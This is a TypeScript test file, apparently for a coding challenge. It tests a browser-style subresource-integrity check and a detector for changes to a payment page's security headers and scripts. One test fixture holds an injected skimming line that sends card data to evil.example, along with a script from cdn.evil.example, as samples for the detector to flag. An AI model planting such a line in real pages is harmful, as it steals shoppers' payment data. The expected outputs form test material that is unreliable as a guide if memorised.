import { createHash } from "node:crypto";
import { describe, expect, it } from "vitest";
import { mulberry32 } from "../../../lib/rng.js";

const digest = (alg: string, s: string | Uint8Array) => createHash(alg).update(s).digest("base64");
const JS = "window.pay = () => 42;\n";
const sri = (alg: "sha256" | "sha384" | "sha512", s: string | Uint8Array = JS) => `${alg}-${digest(alg, s)}`;

describe("Challenge 1: check a script against its integrity metadata the way browsers do", () => {
  it("matches, mismatches or finds no metadata", async () => {
    // @ts-expect-error challenge
    const { checkIntegrity } = await import("./payment-pages-and-script-integrity.js");
    expect(checkIntegrity(JS, sri("sha384"))).toBe("match");
    expect(checkIntegrity(JS + " ", sri("sha384"))).toBe("mismatch");
    expect(checkIntegrity(JS, "")).toBe("no metadata");
    expect(checkIntegrity(JS, "md5-abc sha1-def")).toBe("no metadata");
    expect(checkIntegrity(new TextEncoder().encode(JS), sri("sha256"))).toBe("match");
  });

  it("uses only the strongest algorithm present", async () => {
    // @ts-expect-error challenge
    const { checkIntegrity } = await import("./payment-pages-and-script-integrity.js");
    expect(checkIntegrity(JS, `${sri("sha256")} sha512-${digest("sha512", "other")}`)).toBe("mismatch");
    expect(checkIntegrity(JS, `sha384-${digest("sha384", "old")} ${sri("sha384")}`)).toBe("match");
    expect(checkIntegrity(JS, `${sri("sha256")} md5-zzz`)).toBe("match");
    expect(checkIntegrity(JS, `\n\t${sri("sha512")}?ct=application/javascript  `)).toBe("match");
    expect(checkIntegrity(JS, `sha256-${digest("sha256", JS).slice(0, -2)}`)).toBe("mismatch");
  });

  it("property: the right hash always matches and any changed byte never does", async () => {
    // @ts-expect-error challenge
    const { checkIntegrity } = await import("./payment-pages-and-script-integrity.js");
    const rng = mulberry32(123);
    for (let round = 0; round < 100; round++) {
      const bytes = Uint8Array.from({ length: rng.int(0, 64) }, () => rng.int(0, 255));
      const alg = (["sha256", "sha384", "sha512"] as const)[rng.int(0, 2)]!;
      expect(checkIntegrity(bytes, sri(alg, bytes))).toBe("match");
      if (bytes.length) {
        const changed = bytes.slice();
        const i = rng.int(0, changed.length - 1);
        changed[i] = (changed[i]! + 1) % 256;
        expect(checkIntegrity(changed, sri(alg, bytes))).toBe("mismatch");
      }
    }
  });
});

const baseline = {
  headers: { "Content-Security-Policy": "script-src 'self' https://js.pay.example; connect-src 'self'", "Integrity-Policy": "blocked-destinations=(script)", "Cache-Control": "no-store" },
  scripts: [{ src: "https://js.pay.example/v3", integrity: "sha384-AAA" }, { src: "/app.js", integrity: "sha384-BBB" }, { inline: "window.cart = 3;" }],
};

describe("Challenge 2: detect changes to a payment page as the browser receives it", () => {
  it("reports nothing for the same page with reordered sources and different spacing", async () => {
    // @ts-expect-error challenge
    const { detectChanges } = await import("./payment-pages-and-script-integrity.js");
    const same = {
      headers: { "content-security-policy": " connect-src 'self';  script-src https://js.pay.example   'self' ;", "integrity-policy": "blocked-destinations=(script)", "cache-control": "max-age=60" },
      scripts: [{ src: "/app.js", integrity: "sha384-BBB" }, { inline: "  window.cart = 3;\n" }, { src: "https://js.pay.example/v3", integrity: "sha384-AAA" }],
    };
    expect(detectChanges(baseline, same)).toEqual([]);
  });

  it("reports changed security headers and added, removed and altered scripts", async () => {
    // @ts-expect-error challenge
    const { detectChanges } = await import("./payment-pages-and-script-integrity.js");
    const inlineId = `sha256-${digest("sha256", "window.cart = 3;")}`;
    const evilId = `sha256-${digest("sha256", "fetch('https://evil.example/c?'+card)")}`;
    const observed = {
      headers: { "Content-Security-Policy": "script-src 'self' https://js.pay.example https://cdn.evil.example; connect-src 'self'", "Integrity-Policy-Report-Only": "blocked-destinations=(script)" },
      scripts: [
        { src: "https://js.pay.example/v3", integrity: "sha384-AAA" },
        { src: "/app.js" },
        { src: "https://cdn.evil.example/k.js" },
        { inline: "fetch('https://evil.example/c?'+card)" },
      ],
    };
    expect(detectChanges(baseline, observed)).toEqual([
      { kind: "header", id: "content-security-policy", change: "changed" },
      { kind: "header", id: "integrity-policy", change: "removed" },
      { kind: "header", id: "integrity-policy-report-only", change: "added" },
      { kind: "inline", id: evilId, change: "added" },
      { kind: "inline", id: inlineId, change: "removed" },
      { kind: "script", id: "/app.js", change: "integrity changed" },
      { kind: "script", id: "https://cdn.evil.example/k.js", change: "added" },
    ].sort((a, b) => (a.kind + " " + a.id < b.kind + " " + b.id ? -1 : 1)));
  });

  it("property: a page never differs from itself, and any added script is reported", async () => {
    // @ts-expect-error challenge
    const { detectChanges } = await import("./payment-pages-and-script-integrity.js");
    const rng = mulberry32(1230);
    for (let round = 0; round < 100; round++) {
      const scripts = Array.from({ length: rng.int(0, 6) }, (_, i) => (rng.next() < 0.5 ? { src: `/s${i}.js`, integrity: `sha384-${rng.int(0, 9)}` } : { inline: `x${i}=${rng.int(0, 9)}` }));
      const page = { headers: { "Content-Security-Policy": `script-src 'self' h${rng.int(0, 3)}` }, scripts };
      expect(detectChanges(page, { headers: { ...page.headers }, scripts: [...scripts].reverse() })).toEqual([]);
      const extra = { src: `https://x${round}.example/a.js` };
      expect(detectChanges(page, { ...page, scripts: [...scripts, extra] })).toEqual([{ kind: "script", id: extra.src, change: "added" }]);
    }
  });
});
